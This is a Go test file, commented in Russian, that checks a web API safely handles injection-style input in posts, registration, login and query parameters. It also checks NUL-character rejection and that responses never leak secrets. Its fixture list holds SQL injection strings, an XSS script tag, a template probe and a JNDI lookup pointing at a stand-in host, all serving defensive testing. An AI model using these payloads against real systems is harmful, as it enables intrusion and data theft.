package handler_test

// Сквозные проверки безопасности: ввод, похожий на атаку, обрабатывается как обычные данные.

import (
	"fmt"
	"strings"
	"testing"
)

// Типичные строки для SQL-инъекций, XSS и «странных» символов.
var hostile = []string{
	`'; DROP TABLE users; --`,
	`" OR 1=1 --`,
	`Robert'); DROP TABLE posts;--`,
	`' OR '1'='1`,
	`x' UNION SELECT password_hash FROM users --`,
	`1; SELECT pg_sleep(5)`,
	`<script>alert(1)</script>`,
	`${jndi:ldap://evil.example/a}`,
	"line1\nline2\ttab",
	`\\ \' \" %s %d {{7*7}}`,
}

func jsonString(s string) string { return fmt.Sprintf("%q", s) }

func TestHostileText_IsStoredAndReturnedLiterally(t *testing.T) {
	srv := newServer(t)
	_, tok := register(t, srv, "Анна", "a@x.io", "s3cret-pass")

	for i, evil := range hostile {
		status, body, _ := call(t, srv, "POST", "/posts", fmt.Sprintf(`{"title":%s,"body":%s}`, jsonString(evil), jsonString("тело "+evil)), tok)
		if status != 201 {
			t.Fatalf("payload %d (%q): status %d, body %s", i, evil, status, body)
		}
		if got := field(t, body, "title"); got != strings.TrimSpace(evil) {
			t.Errorf("payload %d: title came back as %q, want %q", i, got, strings.TrimSpace(evil))
		}
	}

	// Ничего не сломалось: таблицы на месте, все посты читаются.
	status, body, _ := call(t, srv, "GET", "/posts?limit=100", "", tok)
	if status != 200 || strings.Count(body, `"id"`) < len(hostile) {
		t.Errorf("list after hostile input: %d %.200s", status, body)
	}
	if status, _, _ = call(t, srv, "GET", "/me", "", tok); status != 200 {
		t.Errorf("/me after hostile input: %d", status)
	}
}

func TestHostileName_InRegistrationAndProfile(t *testing.T) {
	srv := newServer(t)
	for i, evil := range hostile {
		email := fmt.Sprintf("h%d@x.io", i)
		status, body, _ := call(t, srv, "POST", "/auth/register",
			fmt.Sprintf(`{"name":%s,"email":%q,"password":"s3cret-pass"}`, jsonString(evil), email), "")
		if status != 201 && status != 400 { // 400 допустим: имя может не пройти проверку длины
			t.Errorf("name %q: status %d (%s), want 201 or 400, never 500", evil, status, body)
		}
	}
}

func TestHostileEmailAndLoginAreRejectedOrHarmless(t *testing.T) {
	srv := newServer(t)
	register(t, srv, "Анна", "a@x.io", "s3cret-pass")

	for _, evil := range []string{`' OR '1'='1`, `a@x.io' --`, `a@x.io' OR 'a'='a`, `" OR ""="`} {
		// вход: ни один «взломанный» email не должен пускать
		status, body, _ := call(t, srv, "POST", "/auth/login", fmt.Sprintf(`{"email":%s,"password":%s}`, jsonString(evil), jsonString(evil)), "")
		if status != 401 {
			t.Errorf("login with %q: status %d (%s), want 401", evil, status, body)
		}
		// регистрация: либо отклонено как невалидный email, либо принято как обычная строка, но не 500
		status, body, _ = call(t, srv, "POST", "/auth/register", fmt.Sprintf(`{"name":"Хакер","email":%s,"password":"s3cret-pass"}`, jsonString(evil)), "")
		if status == 500 {
			t.Errorf("register with %q: 500 %s", evil, body)
		}
	}
}

func TestHostileQueryParameters(t *testing.T) {
	srv := newServer(t)
	_, tok := register(t, srv, "Анна", "a@x.io", "s3cret-pass")
	createPost(t, srv, tok, "обычный")

	for _, q := range []string{
		"?author_id=1%20OR%201%3D1",
		"?author_id=1;DROP%20TABLE%20posts",
		"?limit=1%3B%20SELECT%20pg_sleep(5)",
		"?offset=-1%20UNION%20SELECT",
		"?limit=%27",
	} {
		status, body, _ := call(t, srv, "GET", "/posts"+q, "", tok)
		if status != 400 {
			t.Errorf("%s: status %d (%s), want 400 (numbers only)", q, status, body)
		}
	}
	for _, path := range []string{"/posts/1%20OR%201%3D1", "/posts/1;DROP", "/users/'", "/users/1%27"} {
		if status, _, _ := call(t, srv, "GET", path, "", tok); status != 400 && status != 404 {
			t.Errorf("GET %s: status %d, want 400/404", path, status)
		}
	}
}

func TestNULCharacterIsRejectedNotAnInternalError(t *testing.T) {
	// PostgreSQL не хранит NUL в тексте; без проверки это был бы 500 на ввод клиента.
	srv := newServer(t)
	_, tok := register(t, srv, "Анна", "a@x.io", "s3cret-pass")

	for name, tc := range map[string]struct{ method, path, body, tok string }{
		"post title":    {"POST", "/posts", `{"title":"a\u0000b","body":"x"}`, tok},
		"post body":     {"POST", "/posts", `{"title":"t","body":"a\u0000b"}`, tok},
		"register name": {"POST", "/auth/register", `{"name":"a\u0000b","email":"n@x.io","password":"s3cret-pass"}`, ""},
		"password":      {"POST", "/auth/register", `{"name":"Имя","email":"p@x.io","password":"abcdefgh\u0000"}`, ""},
		"profile name":  {"PUT", "/me", `{"name":"a\u0000b","email":"a@x.io"}`, tok},
	} {
		status, body, _ := call(t, srv, tc.method, tc.path, tc.body, tc.tok)
		if status != 400 || errCode(t, body) != "validation_failed" {
			t.Errorf("%s: %d %s, want 400 validation_failed", name, status, body)
		}
	}
}

func TestResponsesNeverContainSecrets(t *testing.T) {
	srv := newServer(t)
	_, tok := register(t, srv, "Анна", "a@x.io", "s3cret-pass")
	createPost(t, srv, tok, "t")

	for _, path := range []string{"/me", "/users", "/users/1", "/posts", "/posts/1"} {
		_, body, _ := call(t, srv, "GET", path, "", tok)
		for _, secret := range []string{"s3cret-pass", "pbkdf2", "password", "Hash", tok} {
			if strings.Contains(body, secret) {
				t.Errorf("GET %s leaks %q: %.200s", path, secret, body)
			}
		}
	}
}
